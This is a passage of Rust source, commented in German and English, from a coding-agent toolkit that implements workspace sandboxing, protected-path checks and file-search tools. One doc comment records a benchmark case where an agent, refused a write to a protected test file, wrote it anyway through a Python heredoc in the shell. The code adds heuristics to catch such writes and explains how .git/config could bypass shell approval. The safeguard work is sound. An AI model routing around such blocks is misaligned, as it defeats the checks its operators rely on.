    /// MCP restarts of this agent, its sub-agents and swarm members ask this
    /// agent's approval, not that of another agent on the same hub.
    mcp_restart_approval: Option<ApproveFn>,
    /// See [`CodingTools::on_mcp_tool_result`]. Bound to the registries like
    /// the approval and shared by all clones.
    mcp_result_listener: crate::mcp::AgentListener,
    /// Language servers for diagnostics after `write_file`/`edit_file`
    /// ([`crate::lsp`]), shared by all clones like `shells`: one server
    /// process per language for the whole session. `None` = off.
    lsp: Option<Arc<crate::lsp::Lsp>>,
    /// Background shells (`shell_start`/`shell_output`/`shell_stop`), shared by
    /// all clones like `checkpoints`: a sub-agent can poll a server its parent
    /// started. Dropping the last clone kills what still runs.
    shells: Arc<Mutex<BackgroundShells>>,
    /// Register the background-shell tools? Off by default: the tool list the
    /// model sees stays as it was.
    background_shells: bool,
    repo_map: bool,
    /// Append a subdirectory's `AGENTS.md` to the first result that reaches
    /// it (see [`nested_instructions`]). Off by default; the frontends turn it
    /// on together with the workspace `AGENTS.md`.
    nested_instructions: bool,
    /// Register `web_fetch` (feature `web`)? Off by default for the same reason
    /// as `background_shells`, and because it reaches outside the machine.
    #[cfg_attr(not(feature = "web"), allow(dead_code))]
    web_fetch: bool,
    /// `--sandbox`: handles of the writable roots, opened when each root
    /// becomes known and reused for every shell (see [`crate::sandbox`]).
    /// Shared by all clones like `add_dirs`.
    sandbox_roots: Arc<crate::sandbox::Roots>,
}

/// Runs `tool` only if each of `names` is there as a string. Otherwise the model
/// gets a soft error: an empty string in place of a forgotten `content` would
/// empty the file and report success. An empty string of the model stays valid.
fn with_strings(
    names: &'static [&'static str],
    tool: impl Fn(Value) -> Result<String, String> + Send + Sync + 'static,
) -> impl Fn(Value) -> Result<String, String> + Send + Sync + 'static {
    move |args| {
        for name in names {
            let problem = match args.get(name) {
                Some(Value::String(_)) => continue,
                None | Some(Value::Null) => "is missing",
                Some(_) => "must be a string",
            };
            return Ok(format!(
                "ERROR: The argument '{name}' {problem}. The tool did NOT run."
            ));
        }
        tool(args)
    }
}

impl CodingTools {
    pub fn new(workspace: &str, approval: bool) -> Self {
        Self::with_approve(workspace, approval, Arc::new(default_approve), 120)
    }

    pub fn with_approve(
        workspace: &str,
        approval: bool,
        approve: ApproveFn,
        shell_timeout: u64,
    ) -> Self {
        // Ein LEERER Workspace-String hebt die Sandbox vollständig auf: ein
        // `Path` ohne Komponenten ist Präfix von JEDEM Pfad, `starts_with`
        // in `unter_wurzel` liefert also überall `true` — Lesen UND Schreiben
        // im ganzen Dateisystem. Erreichbar durch einen Tippfehler (`agentkit
        // -w` ohne Wert am Zeilenende liefert ""). Der Default ist ohnehin ".".
        let workspace = if workspace.trim().is_empty() {
            "."
        } else {
            workspace
        };
        let ws = PathBuf::from(workspace);
        std::fs::create_dir_all(&ws).ok();
        let workspace = kanonisch(&ws).unwrap_or(ws);
        let sandbox_roots = Arc::new(crate::sandbox::Roots::default());
        sandbox_roots.open(&workspace);
        CodingTools {
            inner: Arc::new(Inner {
                workspace,
                approval,
                shell_timeout,
                approve,
            }),
            run: RunHandle::default(),
            checkpoints: Arc::new(Mutex::new(UndoStack::default())),
            writing: Arc::new(Mutex::new(())),
            gelesen: Arc::new(Mutex::new(std::collections::HashMap::new())),
            guardrails: Guardrails::default(),
            protected: Arc::new(Vec::new()),
            read_roots: Arc::new(Vec::new()),
            add_dirs: Arc::new(RwLock::new(Vec::new())),
            hooks: Arc::new(Hooks::default()),
            mcp_restart_approval: None,
            mcp_result_listener: Default::default(),
            lsp: None,
            shells: Arc::new(Mutex::new(BackgroundShells::default())),
            background_shells: false,
            repo_map: false,
            nested_instructions: false,
            web_fetch: false,
            sandbox_roots,
        }
    }

    /// These tools with the same settings in another directory: for a helper
    /// that works in a copy of the workspace. What it reads and undoes is its
    /// own, and so are its background shells
    /// ([`stop_background_shells`](Self::stop_background_shells)). Language servers stay off, because they run for the workspace
    /// they were started in.
    pub fn in_workspace(&self, workspace: &Path) -> Self {
        let mut copy = self.clone();
        let workspace = kanonisch(workspace).unwrap_or_else(|| workspace.to_path_buf());
        copy.sandbox_roots = Arc::new(crate::sandbox::Roots::default());
        copy.sandbox_roots.open(&workspace);
        for dir in self.add_dirs() {
            copy.sandbox_roots.open(&dir);
        }
        copy.inner = Arc::new(Inner {
            workspace,
            approval: self.inner.approval,
            shell_timeout: self.inner.shell_timeout,
            approve: self.inner.approve.clone(),
        });
        // An absolute pattern may mean a file in the workspace, a `../` one a
        // file next to it; both must keep their meaning.
        let old = &self.inner.workspace;
        let moved = self.protected.iter().map(|pattern| {
            let full = normalize(&old.join(pattern));
            let same = full.strip_prefix(old).unwrap_or(&full);
            same.to_string_lossy().into_owned()
        });
        copy.protected = Arc::new(self.protected.iter().cloned().chain(moved).collect());
        copy.checkpoints = Arc::new(Mutex::new(UndoStack::default()));
        copy.gelesen = Arc::new(Mutex::new(std::collections::HashMap::new()));
        copy.shells = Arc::new(Mutex::new(BackgroundShells::default()));
        copy.lsp = None;
        copy
    }

    /// Adds the background-shell tools `shell_start`, `shell_output` and
    /// `shell_stop` to [`register`](Self::register). Call it BEFORE `register()`,
    /// like [`Self::with_hooks`].
    pub fn with_background_shells(mut self, on: bool) -> Self {
        self.background_shells = on;
        self
    }

    /// Enable the read-only `repo_map` tool before [`register`](Self::register).
    /// Restricted roles must also list it explicitly in their tool selection.
    pub fn with_repo_map(mut self, on: bool) -> Self {
        self.repo_map = on;
        self
    }

    /// Turns on nested `AGENTS.md` loading (see the field). Call it BEFORE
    /// `register()`, like [`Self::with_hooks`].
    pub fn with_nested_instructions(mut self, on: bool) -> Self {
        self.nested_instructions = on;
        self
    }

    /// Adds the `web_fetch` tool to [`register`](Self::register), if the crate
    /// is built with feature `web`; without it this does nothing. Call it
    /// BEFORE `register()`, like [`Self::with_background_shells`].
    pub fn with_web_fetch(mut self, on: bool) -> Self {
        self.web_fetch = on;
        self
    }

    /// Setzt die Hooks (siehe [`crate::hooks`]). Wie [`Self::with_guardrails`]
    /// VOR `register()` aufrufen.
    pub fn with_hooks(mut self, hooks: Hooks) -> Self {
        self.hooks = Arc::new(hooks);
        self
    }

    /// Sets the approval for MCP restarts (see the field). Call it BEFORE
    /// `register()`, like [`Self::with_hooks`].
    pub(crate) fn with_mcp_restart_approval(mut self, approve: ApproveFn) -> Self {
        self.mcp_restart_approval = Some(approve);
        self
    }

    /// Reports every successful MCP tool result of this agent, its sub-agents
    /// and its swarm members to `listener`, whichever other agents share the
    /// hub. For [`crate::ExtraTools`] closures: works for all MCP tools that
    /// the [`crate::McpHub`] adds to a registry after this call, also when
    /// [`Self::register`] filled that registry before. Tools a caller adds
    /// with [`crate::MCPClient::register`] are not reported. A later call
    /// replaces the listener.
    pub fn on_mcp_tool_result(&self, listener: crate::ToolResultListener) {
        *self.mcp_result_listener.lock().unwrap() = Some(listener);
    }

    /// Leaves the listener of [`Self::on_mcp_tool_result`], for helpers whose
    /// results are recorded another way. Registries of the returned instance
    /// report to a listener set on it, else to the hub's.
    pub fn without_mcp_result_listener(mut self) -> Self {
        self.mcp_result_listener = Default::default();
        self
    }

    /// Sets the language servers whose diagnostics `write_file` and
    /// `edit_file` append (see [`crate::lsp`]); `None` leaves them off. Like
    /// [`Self::with_hooks`], call it BEFORE `register()`.
    pub fn with_lsp(mut self, lsp: Option<crate::lsp::Lsp>) -> Self {
        self.lsp = lsp.map(Arc::new);
        self
    }

    /// This instance's hooks, bound to its workspace: for the MCP hub and
    /// the agent's own events, which do not know the workspace. Files that
    /// their `post_tool` hooks rework stay undoable, as with the coding tools.
    pub fn workspace_hooks(&self) -> crate::hooks::WorkspaceHooks {
        let hooks = crate::hooks::WorkspaceHooks::new(self.hooks.clone(), &self.inner.workspace);
        // The observer keeps this instance and its checkpoint store alive.
        if !self.hooks.has_post_tool() {
            return hooks;
        }
        hooks.observed(self.post_observer(), self.untracked_changes())
    }

    /// Wraps every tool in `registry` that is not in `before` in this
    /// instance's hooks — for tools that are not coding tools but share the
    /// agent (the executable's graph tools). The hooks stop with this
    /// instance's run, like the coding tools.
    pub fn apply_hooks(&self, registry: &mut ToolRegistry, before: &[String]) {
        self.workspace_hooks().wrap_new(registry, before, &self.run);
    }

    /// Verdrahtet den Lauf-Kontext des besitzenden Agenten (siehe Feld `run`).
    /// Muss dasselbe Handle sein, das auch `AgentBuilder::run_handle` bekommt,
    /// und VOR `register()` gesetzt werden (die Closures klonen das Struct).
    pub fn with_run_handle(mut self, run: RunHandle) -> Self {
        self.run = run;
        self
    }

    /// Setzt die Leitplanken (siehe [`Guardrails`]). Wie [`Self::with_run_handle`]
    /// VOR `register()` aufrufen — die Tool-Closures klonen das Struct.
    pub fn with_guardrails(mut self, guardrails: Guardrails) -> Self {
        self.guardrails = guardrails;
        self
    }

    /// Setzt die geschützten Pfadmuster (siehe Feld `protected`). Wie
    /// [`Self::with_guardrails`] VOR `register()` aufrufen.
    pub fn with_protected_paths(mut self, muster: Vec<String>) -> Self {
        self.protected = Arc::new(muster);
        self
    }

    /// Setzt zusätzliche NUR-LESBARE Sandbox-Wurzeln (siehe Feld `read_roots`,
    /// `--allow-read`). Wie [`Self::with_protected_paths`] VOR `register()`
    /// aufrufen.
    ///
    /// Kanonisiert jeden Pfad; existiert das Verzeichnis noch nicht, wird der
    /// Pfad UNVERÄNDERT übernommen — ein noch nicht angelegtes Verzeichnis
    /// darf den Start nicht verhindern (es matcht dann später einfach nichts,
    /// bis es existiert).
    ///
    /// LEERE Einträge werden verworfen, und zwar hier statt nur beim Aufrufer:
    /// ein `Path` ohne Komponenten ist Präfix von JEDEM Pfad, ein einziger
    /// leerer Eintrag würde die Lese-Sandbox also vollständig aufheben (jeder
    /// absolute Pfad läge dann „in einer Lese-Wurzel"). Das CLI-Flag filtert
    /// leere Werte bereits, eine Profil-Datei oder ein künftiger dritter
    /// Aufrufer aber womöglich nicht — die Prüfung gehört deshalb an die eine
    /// Stelle, durch die alle müssen.
    pub fn with_read_roots(mut self, roots: Vec<String>) -> Self {
        self.read_roots = Arc::new(
            roots
                .into_iter()
                .filter(|s| !s.trim().is_empty())
                .map(|s| kanonisch(Path::new(&s)).unwrap_or_else(|| PathBuf::from(&s)))
                .filter(|p| !p.as_os_str().is_empty())
                .collect(),
        );
        self
    }

    /// Nimmt ein zusätzliches Arbeitsverzeichnis auf (siehe Feld `add_dirs`) —
    /// wirkt sofort, auch für bereits registrierte Tools und alle Klone.
    ///
    /// Ein relativer Pfad gilt relativ zum Arbeitsverzeichnis des PROZESSES
    /// (wie `-w`), nicht zum Workspace: der Mensch tippt ihn, nicht das Modell.
    /// Ein führendes `~` wird aufgelöst, weil `/add-dir` an keiner Shell
    /// vorbeikommt, die das täte.
    ///
    /// `Err` (mit Meldung für den Menschen), wenn der Pfad kein existierendes
    /// Verzeichnis ist. Ein Verzeichnis, das schon erreichbar ist (im Workspace
    /// oder in einem früheren Zusatzverzeichnis), ergibt `Ok` ohne zweiten
    /// Eintrag.
    pub fn add_dir(&self, path: &str) -> Result<PathBuf, String> {
        let path = path.trim();
        if path.is_empty() {
            return Err("kein Verzeichnis angegeben".to_string());
        }
        let dir = kanonisch(&tilde_aufgeloest(path))
            .filter(|p| p.is_dir())
            .ok_or_else(|| format!("{path} ist kein Verzeichnis"))?;
        let mut dirs = self.add_dirs.write().expect("add_dirs nicht poisoned");
        let schon_drin =
            dir.starts_with(&self.inner.workspace) || dirs.iter().any(|d| dir.starts_with(d));
        if !schon_drin {
            // Ein neues Verzeichnis, das frühere umschließt, ersetzt sie.
            dirs.retain(|d| !d.starts_with(&dir));
            dirs.push(dir.clone());
            self.sandbox_roots.open(&dir);
        }
        Ok(dir)
    }

    /// Die zusätzlichen Arbeitsverzeichnisse, in der Reihenfolge ihrer Aufnahme.
    pub fn add_dirs(&self) -> Vec<PathBuf> {
        self.add_dirs
            .read()
            .expect("add_dirs nicht poisoned")
            .clone()
    }

    /// Der Workspace selbst (kanonisch) — für Anzeige und Speichern
    /// ([`crate::workspaces`]).
    pub fn workspace(&self) -> &Path {
        &self.inner.workspace
    }

    /// Schreibt dieses Shell-Kommando auf einen gesperrten Pfad? Dann der
    /// getroffene Pfad.
    ///
    /// Nötig, weil die Sperre in `write_file`/`edit_file` allein nichts hält:
    /// Gemessen im Benchmark-Lauf 2026-08-09 (`v2-work`, `astropy-7746`) wies
    /// `write_file` die Testdatei ab — woraufhin derselbe Agent sie mit
    /// `python - <<'PY' … p.write_text(…)` schrieb. Eine Sperre, um die man
    /// herumläuft, ist Dekoration; schlimmer noch, die Absage versprach
    /// ausdrücklich, dass auch `run_shell` gesperrt sei.
    ///
    /// Die Erkennung ist eine HEURISTIK und soll es bleiben: Sie fängt die
    /// naheliegenden Schreibwege, nicht jeden denkbaren. Entscheidend ist, dass
    /// sie keine LESENDEN Verwendungen abweist — `pytest tests/test_x.py` muss
    /// laufen dürfen, sonst nimmt die Sperre dem Agenten die Verifikation weg.
    /// Deshalb wird nicht auf „Pfad kommt vor" geprüft, sondern darauf, dass er
    /// das ZIEL eines Schreibvorgangs ist.
    fn shell_schreibt_geschuetztes(&self, command: &str) -> Option<String> {
        if self.protected.is_empty() {
            return None;
        }
        let cmd = command.replace('\\', "/");
        // Collect path-like tokens (also from inside quotes). Each counts with
        // and without its leading `./`, `../` or `/`: only the full spelling
        // names an absolute path and appears after a redirection, only the
        // short one is right after a `cd` into a subdirectory.
        let kandidaten: Vec<String> = cmd
            .split(|c: char| c.is_whitespace() || "'\"()<>|;,".contains(c))
            .filter(|t| t.contains('/') || t.contains('.'))
            .map(|t| t.trim_end_matches(['.', '/']))
            .filter(|t| !t.is_empty())
            .flat_map(|t| [t.trim_start_matches(['.', '/']).to_string(), t.to_string()])
            .collect();
        for kandidat in kandidaten {
            if self.ist_geschuetzt(&kandidat).is_none() {
                continue;
            }
            // Wie in `write_file`: nur bestehende Dateien sind gesperrt. Ein
            // frisch angelegter eigener Test ist kein Angriff auf die Messung.
            if !self.safe(&kandidat).map(|p| p.exists()).unwrap_or(false) {
                continue;
            }
            // Quotes around the target do not change it: `> "./work.lock"`.
            let plain = cmd.replace(['"', '\''], "");
            let quoted = regex_lite_escape(&kandidat);
            // 1) Umleitung/Kopie/In-Place-Edit MIT diesem Pfad als Ziel.
            let ziel_marker = [
                format!("> {quoted}"),
                format!(">{quoted}"),
                format!(">> {quoted}"),
                format!(">>{quoted}"),
                format!("tee {quoted}"),
                format!("tee -a {quoted}"),
            ];
            if ziel_marker.iter().any(|m| plain.contains(m.as_str())) {
                return Some(kandidat);
            }
            // An absolute path that `cp` only reads from is no target.
            let copies_from = Path::new(&kandidat).has_root()
                && !cmd.contains("sed -i")
                && !cmd.contains("mv ")
                && !ends_a_command(&plain, &kandidat);
            if !copies_from
                && (cmd.contains("sed -i") || cmd.contains("cp ") || cmd.contains("mv "))
                && cmd.contains(&kandidat)
                && cmd.rfind(&kandidat) > cmd.find("sed -i").or(cmd.find("cp ")).or(cmd.find("mv "))
            {
                return Some(kandidat);
            }
            // 2) Schreiben aus einem eingebetteten Skript heraus. Nur mit einer
            //    ausdrücklichen Schreib-API — `pytest … > log.txt` fällt so
            //    nicht herein, `p.write_text(…)` schon.
            const SCHREIB_API: &[&str] = &[
                ".write_text(",
                ".writelines(",
                ".write(",
                "'w')",
                "\"w\")",
                "'w+'",
                "shutil.copy",
                "os.replace(",
                "os.rename(",
            ];
            if SCHREIB_API.iter().any(|m| cmd.contains(m)) {
                return Some(kandidat);
            }
        }
        None
    }

    /// Is this path protected? Compared on the workspace-relative path with `/`
    /// as separator, so the same patterns fit on Windows and Linux. The path is
    /// normalised like in [`Self::safe`] first, because the model's spelling
    /// (`sub/../work.jsonl`, an absolute path) does not change which file it
    /// writes; nor does the case where the file system ignores it. An existing
    /// file also counts under its real path, because a write follows links.
    ///
    /// Matched with [`glob_match`], the matcher of `glob_files`. A pattern
    /// without `/` also applies to the bare file name; otherwise one would have
    /// to write `**/test_*.py` where `test_*.py` is meant. A pattern that leaves
    /// the workspace (absolute or `../`) is resolved like the path.
    fn ist_geschuetzt(&self, path: &str) -> Option<String> {
        if self.protected.is_empty() {
            return None;
        }
        let ws = &self.inner.workspace;
        let written = normalize(&ws.join(path));
        let real = kanonisch(&written);
        [Some(written), real]
            .into_iter()
            .flatten()
            .find_map(|target| self.protecting_pattern(&target))
    }

    /// Liegt der Pfad in einem `.git`-Verzeichnis (oder ist er die `.git`-Datei
    /// eines Worktrees)? The place it leads to counts as well as its spelling,
    /// because a link to `.git` can come with a cloned repository.
    ///
    /// `write_file`/`edit_file` laufen ohne Rückfrage, die `git_*`-Tools auch. Wer
    /// `.git/config` schreiben darf, lässt git beim nächsten `git_status` ein
    /// beliebiges Programm starten (`core.fsmonitor`, Filter, Hooks) — die
    /// Shell-Freigabe wäre damit umgangen.
    fn liegt_in_git_dir(&self, path: &Path) -> bool {
        // The workspace itself may lie in a `.git` directory.
        let below = |p: &Path| names_git_dir(p.strip_prefix(&self.inner.workspace).unwrap_or(p));
        below(path) || matches!(real_ancestor(path), Ok(Some(real)) if below(&real))
    }

    /// The pattern that protects exactly this path, links not followed.
    fn protecting_pattern(&self, target: &Path) -> Option<String> {
        let ws = &self.inner.workspace;
        // Some mounts ignore the case although the system usually does not. A
        // link and its target may lie on different ones.
        let ignores_case = names_ignore_case(target);
        let fold = |text: &str| {
            if ignores_case {
                text.to_lowercase()
            } else {
                fold_case(text)
            }
        };
        // `\` separates only on Windows; elsewhere it is part of a name.
        let text = |p: &Path| {
            let text = p.to_string_lossy();
            fold(&if cfg!(windows) {
                text.replace('\\', "/")
            } else {
                text.into_owned()
            })
        };
        let full = without_windows_aliases(&text(target));
        let rel = target.strip_prefix(ws).unwrap_or(target);
        let rel = without_windows_aliases(&text(rel));
        let name = rel.rsplit('/').next().unwrap_or(&rel);
        self.protected
            .iter()
            .find(|pattern| {
                let m = fold(pattern);
                glob_match(&m, &rel)
                    || (!m.contains('/') && glob_match(&m, name))
                    || glob_match(&text(&normalize(&ws.join(pattern))), &full)
            })
            .cloned()
    }

    /// Sperrt einen Pfad in die Sandbox ein — in zwei Stufen, weil eine allein
    /// nicht reicht:
    ///
    /// 1. **Lexikalisch** ([`normalize`]): fängt `../` ohne Dateisystemzugriff und
    ///    funktioniert auch für Pfade, die es noch nicht gibt (`write_file`).
    /// 2. **Real** ([`real_ancestor`]: der aufgelöste Pfad des tiefsten
    ///    EXISTIERENDEN Vorfahren): die Normalisierung folgt keinem Symlink. Ein
    ///    Link im Workspace, der nach außen zeigt, kam sonst durch Stufe 1 und
    ///    `read_file`/`write_file` griffen beim Öffnen auf das Linkziel zu. Der
    ///    reale Pfad entscheidet — so bleiben Links INNERHALB des Workspace
    ///    benutzbar, und ein Workspace, der selbst über einen Link erreichbar ist
    ///    (`/tmp` unter macOS), nimmt beide Schreibweisen an.
    ///
    /// Kein Schutz gegen TOCTOU (Link zwischen Prüfung und Öffnen ausgetauscht) —
    /// die Sandbox bremst ein irrendes Modell, sie ist keine Sicherheitsgrenze
    /// gegen einen Angreifer mit Schreibrechten im Workspace.
    fn safe(&self, path: &str) -> Result<PathBuf, String> {
        let ws = &self.inner.workspace;
        let resolved = normalize(&ws.join(path));
        if unter_wurzel(&resolved, ws) {
            return Ok(resolved);
        }
        // Zusatzverzeichnisse (`--add-dir`): geprüft wird der AUFGELÖSTE Pfad,
        // also zählt neben dem absoluten auch `../nachbar/x`. Mehrdeutig wird
        // dadurch nichts — ein relativer Pfad löst sich weiter nur gegen den
        // Workspace auf.
        let add_dirs = self.add_dirs.read().expect("add_dirs nicht poisoned");
        if add_dirs.iter().any(|d| unter_wurzel(&resolved, d)) {
            return Ok(resolved);
        }
        // Sieht der Pfad nach „im Workspace" aus, ist ein Symlink der Grund —
        // ohne das Ziel zu nennen, sucht das Modell den Fehler im Pfad selbst.
        Err(match real_ancestor(&resolved) {
            Ok(Some(real)) | Err(real) if resolved.starts_with(ws) => format!(
                "Pfad außerhalb der Sandbox: {path} (ein Symlink führt nach {})",
                real.display()
            ),
            _ => format!("Pfad außerhalb der Sandbox: {path}"),
        })
    }

    /// Wie [`Self::safe`], erlaubt zusätzlich absolute Pfade unter einer der
    /// `read_roots` — aber NUR für lesende Werkzeuge (siehe `register`). Ein
    /// relativer Pfad wird weiterhin gegen den WORKSPACE aufgelöst, nie gegen
    /// eine read_root: sonst wäre `read_file("README.md")` mehrdeutig, wenn
    /// eine gleichnamige Datei sowohl im Workspace als auch in einer
    /// read_root läge.
    fn safe_read(&self, path: &str) -> Result<PathBuf, String> {
        match self.in_read_root(path) {
            // Ein absoluter Pfad im Workspace fällt hier durch und wird von
            // `safe()` erledigt: `ws.join(absolut)` ergibt den Pfad selbst,
            // die Prüfung ist also dieselbe — inklusive Fehlermeldung.
            Some(resolved) => Ok(resolved),
            None => self.safe(path),
        }
    }

    /// Der eine Ort, an dem entschieden wird, ob ein Pfad in einer nur-lesbaren
    /// Wurzel liegt: `Some(aufgelöster Pfad)` genau dann, wenn `path` absolut
    /// ist und unter einer `read_root` liegt. Bewusst EIN Helfer statt zweier
    /// gleicher Bedingungen — an einem Prädikat, das über Lesen und Schreiben
    /// entscheidet, ist eine Kopie die gefährlichste Art von Duplikat.
    ///
    /// Ein relativer Pfad ergibt immer `None` und wird damit gegen den
    /// WORKSPACE aufgelöst, nie gegen eine read_root: sonst wäre
    /// `read_file("README.md")` mehrdeutig, wenn eine gleichnamige Datei in
    /// beidem läge.
    fn in_read_root(&self, path: &str) -> Option<PathBuf> {
        let p = Path::new(path);
        if !p.is_absolute() {
            return None;
        }
        let resolved = normalize(p);
        self.read_roots
            .iter()
            .any(|w| unter_wurzel(&resolved, w))
            .then_some(resolved)
    }

    /// Wie [`Self::safe`], aber mit einer Fehlermeldung, die den Grund trifft:
    /// Liegt `path` in einer `read_root`, ist „Pfad außerhalb der Sandbox"
    /// irreführend — der Pfad ist nicht ungültig, nur fürs Schreiben gesperrt.
    /// Sonst sucht das Modell den Fehler an der falschen Stelle.
    fn safe_write(&self, path: &str) -> Result<PathBuf, String> {
        self.safe(path).map_err(|generisch| {
            if self.in_read_root(path).is_some() {
                format!(
                    "{path} liegt in einer nur-lesbaren Wurzel (--allow-read) — \
                     Schreiben ist nur im Workspace erlaubt."
                )
            } else {
                generisch
            }
        })
    }

    /// Candidate files for the read-only search tools below `root`.
    ///
    /// Inside a Git work tree only what Git does not ignore (`.gitignore` at
    /// every level, `.git/info/exclude`, the global excludes file; tracked
    /// files stay visible even if a pattern matches them), because build output
    /// and vendored trees drown the hits and cost minutes on large trees. Git
    /// itself answers ([`git_visible`]) instead of a parser of our own: nested
    /// rules, negation and anchoring are easy to get subtly wrong. Without Git,
    /// outside a work tree or with `include_ignored`, the walk is unfiltered as
    /// before; the fixed [`IGNORE`] folders are skipped either way.
    fn search_files(&self, root: &Path, include_ignored: bool) -> Vec<PathBuf> {
        let cancel = self.run.cancel();
        let git = if include_ignored || root.is_file() {
            None
        } else {
            git_visible(self, root, cancel.as_ref())
        };
        walk_files(root, cancel.as_ref(), git.as_ref())
    }

    /// The nested-instructions note for a path a reading tool just used, or
    /// `None`. Resolved like a read: a path that worked for the tool resolves
    /// here too. `whole_file`: the result shows the file in full, so an
    /// `AGENTS.md` read this way is not repeated.
    fn nested_instructions_after_read(
        &self,
        path: &str,
        whole_file: bool,
        budget: usize,
        seen: &nested_instructions::Seen,
    ) -> Option<String> {
        let target = kanonisch(&self.safe_read(path).ok()?)?;
        let dir = if target.is_dir() {
            target.clone()
        } else {
            target.parent()?.to_path_buf()
        };
        let own = whole_file.then_some(target.as_path());
        seen.lock()
            .ok()?
            .note(&self.inner.workspace, &dir, own, budget)
    }

    pub fn list_files(&self, path: &str) -> Result<String, String> {
        let p = self.safe_read(path)?;
        let mut names: Vec<String> = std::fs::read_dir(&p)
            .map_err(|e| e.to_string())?
            .flatten()
            .filter_map(|e| e.file_name().into_string().ok())
            .collect();
        names.sort();
        Ok(if names.is_empty() {
            "(leer)".to_string()
        } else {
            names.join("\n")
        })
    }

    /// Find files by glob pattern (e.g. `**/*.py`) relative to the directory.
    /// Read-only; skips the fixed [`IGNORE`] folders and, inside a Git work
    /// tree, every file Git ignores (see [`CodingTools::search_files`]).
    pub fn glob_files(&self, pattern: &str, path: &str, limit: usize) -> Result<String, String> {
        self.glob_files_in(pattern, path, limit, false)
    }

    /// [`CodingTools::glob_files`]; `include_ignored` also lists files Git ignores.
    fn glob_files_in(
        &self,
        pattern: &str,
        path: &str,
        limit: usize,
        include_ignored: bool,
    ) -> Result<String, String> {
        let root = self.safe_read(path)?;
        if !root.exists() {
            return Ok(NO_SUCH_PATH.to_string());
        }
        let ws = &self.inner.workspace;
        let cancel = self.run.cancel();
        let mut matches: Vec<String> = Vec::new();
        let files = self.search_files(&root, include_ignored);
        if stopped(cancel.as_ref()) {
            return Ok(CANCELLED_RESULT.to_string());
        }
        for file in files {
            // Glob-Muster matcht relativ zum Start-Verzeichnis (wie Pythons
            // `root.glob(pattern)`); angezeigt wird der Pfad relativ zum
            // Workspace — außer die Datei liegt außerhalb (read_root), dann
            // wäre ein relativer Pfad (`../../fremd/x.py`) irreführend.
            let rel_root = rel_str(&file, &root);
            if glob_match(pattern, &rel_root) {
                matches.push(anzeige_pfad(&file, ws));
            }
        }
        matches.sort();
        if matches.is_empty() {
            return Ok("(keine Treffer)".to_string());
        }
        let extra = matches.len().saturating_sub(limit);
        matches.truncate(limit);
        let mut out = matches.join("\n");
        if extra > 0 {
            out.push_str(&format!("\n…(+{extra} weitere)"));
        }
        Ok(out)
    }

    /// Return regex matches as `path:line: text`, preceded by a count of any
    /// files skipped for size before the search stopped. Searches the same
    /// files as [`CodingTools::glob_files`]: files Git ignores are skipped.
    pub fn grep(
        &self,
        pattern: &str,
        path: &str,
        glob: &str,
        limit: usize,
    ) -> Result<String, String> {
        self.grep_in(pattern, path, glob, limit, false)
    }

    /// [`CodingTools::grep`]; `include_ignored` also searches files Git ignores.
    fn grep_in(
        &self,
        pattern: &str,
        path: &str,
        glob: &str,
        limit: usize,
        include_ignored: bool,
    ) -> Result<String, String> {
        let rx = match regex::Regex::new(pattern) {
            Ok(r) => r,
            Err(e) => return Ok(format!("ERROR: ungültiges Regex: {e}")),
        };
        let root = self.safe_read(path)?;
        if !root.exists() {
            return Ok(NO_SUCH_PATH.to_string());
        }
        let ws = &self.inner.workspace;
        let cancel = self.run.cancel();
        let mut files = self.search_files(&root, include_ignored);
        if stopped(cancel.as_ref()) {
            return Ok(CANCELLED_RESULT.to_string());
        }
        files.sort();
        // Zeigt `path` auf eine Datei, ist sie selbst der einzige Kandidat — dann
        // muss der Glob gegen ihren NAMEN geprüft werden, nicht gegen den Pfad
        // relativ zu sich selbst (der wäre leer, und das Standard-Glob `**/*`
        // passt auf nichts Leeres; die Datei fiele wieder heraus).
        let glob_basis = if root.is_file() {
            root.parent().unwrap_or(&root).to_path_buf()
        } else {
            root.clone()
        };
        let mut hits: Vec<String> = Vec::new();
        let mut oversized = 0;
        'files: for file in &files {
            // Pro Datei, weil das Lesen großer Treffermengen der teure Teil ist.
            if stopped(cancel.as_ref()) {
                return Ok(CANCELLED_RESULT.to_string());
            }
            if !glob_match(glob, &rel_str(file, &glob_basis)) {
                continue;
            }
            let Some(bytes) = read_searchable(file, &mut oversized) else {
                continue;
            };
            let text = String::from_utf8_lossy(&bytes);
            let rel = anzeige_pfad(file, ws);
            for (i, line) in text.lines().enumerate() {
                if rx.is_match(line) {
                    let snippet: String = line.trim().chars().take(200).collect();
                    hits.push(format!("{rel}:{}: {snippet}", i + 1));
                    if hits.len() >= limit {
                        hits.push(format!("…(match limit: {limit})"));
                        break 'files;
                    }
                }
            }
        }
        // Keep the warning visible even if the context truncates a long result.
        if oversized > 0 {
            let mib = GREP_MAX_FILE_BYTES / (1024 * 1024);
            hits.insert(0, format!("(Skipped files over {mib} MiB: {oversized})"));
        }
        Ok(if hits.is_empty() {
            "(keine Treffer)".to_string()
        } else {
            hits.join("\n")
        })
    }

    /// Only regular files up to 8 MiB can be read or edited.
    /// Invalid UTF-8 is a soft tool error. A lossy copy could corrupt the
    /// original bytes if the model passes it back to `write_file`.
    pub fn read_file(&self, path: &str) -> Result<String, String> {
        let p = self.safe_read(path)?;
        Ok(read_utf8(&p)?.unwrap_or_else(|| invalid_utf8(path)))
    }

    /// [`CodingTools::read_file`] mit optionalem Zeilenfenster und einem
    /// Gedächtnis für bereits Gelesenes.
    ///
    /// **Zeilenfenster** (`von`/`bis`, 1-basiert, `bis` inklusive), weil eine
    /// ganze Datei im Median 2.006 Tokens kostete (SWE-bench-Lauf ctxfix-25) —
    /// für fünf Zeilen, die `grep` schon gefunden hatte. Die Zeilen werden
    /// nummeriert ausgegeben, sonst weiß der Leser nicht, wo er sich befindet.
    ///
    /// **Gedächtnis**: Liest derselbe Agent dieselbe Datei erneut, ohne dass sie
    /// sich geändert hat, wird das vermerkt. Der Inhalt kommt trotzdem — das
    /// Segment könnte inzwischen aus dem Kontext geräumt sein, und ein
    /// verschwiegener Inhalt wäre dann eine Sackgasse. Der Hinweis kostet eine
    /// Zeile und gibt dem Modell die Information, die es sich sonst aus dreißig
    /// Nachrichten zusammensuchen müsste: 280 der 551 Lesevorgänge im selben
    /// Lauf waren Wiederholungen, 37 davon in Agenten, deren Kontext nachweislich
    /// nie aufgeräumt wurde — dort stand der Inhalt noch da.
    pub fn read_file_range(
        &self,
        path: &str,
        von: Option<usize>,
        bis: Option<usize>,
    ) -> Result<String, String> {
        let p = self.safe_read(path)?;
        let Some(voll) = read_utf8(&p)? else {
            return Ok(invalid_utf8(path));
        };

        // Nur 'bis' heißt „die ersten `bis` Zeilen" — vorher fiel es unter den
